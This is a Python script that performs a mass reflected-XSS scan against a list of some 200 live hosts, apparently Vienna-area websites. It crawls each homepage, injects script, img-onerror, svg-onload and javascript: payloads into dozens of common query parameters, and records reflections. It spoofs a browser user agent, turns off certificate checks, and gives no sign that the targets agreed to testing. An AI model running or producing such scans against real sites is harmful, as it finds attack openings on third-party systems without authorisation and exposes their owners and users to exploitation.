import json, requests, urllib3, time, re
from urllib.parse import urljoin

urllib3.disable_warnings()
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
hosts = json.load(open('/tmp/wien_200_hosts.json'))
print(f"Deep XSS scan on {len(hosts)} live Wien hosts...")

params = ["q", "search", "s", "query", "keyword", "name", "id", "page", "url", "redirect", "next", "return", "callback", "lang", "type", "action", "view", "title", "text", "content", "data", "value", "ref", "source", "target", "filter", "category", "sort", "order", "dir", "file", "path", "token", "key", "message", "term", "input", "output", "format", "mode", "lang", "locale", "theme", "style", "color", "size", "width", "height", "template", "layout", "view", "action", "method", "func", "function", "cmd", "command", "exec", "run", "do", "go", "step", "stage", "phase"]

payloads = [
    "<script>alert(1)</script>",
    "\"><img src=x onerror=alert(1)>",
    "'><svg onload=alert(1)>",
    "javascript:alert(1)",
]

found = []
for host in hosts:
    base = f"https://{host}/"
    try:
        r = requests.get(base, headers={"User-Agent": UA}, verify=False, timeout=8, allow_redirects=True)
        if r.status_code != 200:
            continue
        body = r.text
        # Extract all links with query params
        links = re.findall(r'href=["\']([^"\']*)["\']', body)
        all_urls = set()
        for link in links:
            full = urljoin(base, link)
            if host in full:
                all_urls.add(full)
        # Also add base URL
        all_urls.add(base)
        # Test each URL with each param
        for url in list(all_urls)[:20]:
            for param in params:
                for payload in payloads:
                    sep = "&" if "?" in url else "?"
                    test_url = f"{url}{sep}{param}={requests.utils.quote(payload)}"
                    try:
                        r2 = requests.get(test_url, headers={"User-Agent": UA}, verify=False, timeout=8, allow_redirects=True)
                        if payload in r2.text:
                            found.append({"host": host, "url": test_url, "param": param, "payload": payload})
                            print(f"  [HOT] {host} ?{param}= {payload[:30]}")
                    except:
                        pass
    except:
        pass
    if len(found) > 0 and len(found) % 5 == 0:
        print(f"  Total found so far: {len(found)}", flush=True)

print(f"\nTotal found: {len(found)}")
json.dump(found, open('/tmp/wien_xss_deep2_results.json','w'), indent=2)
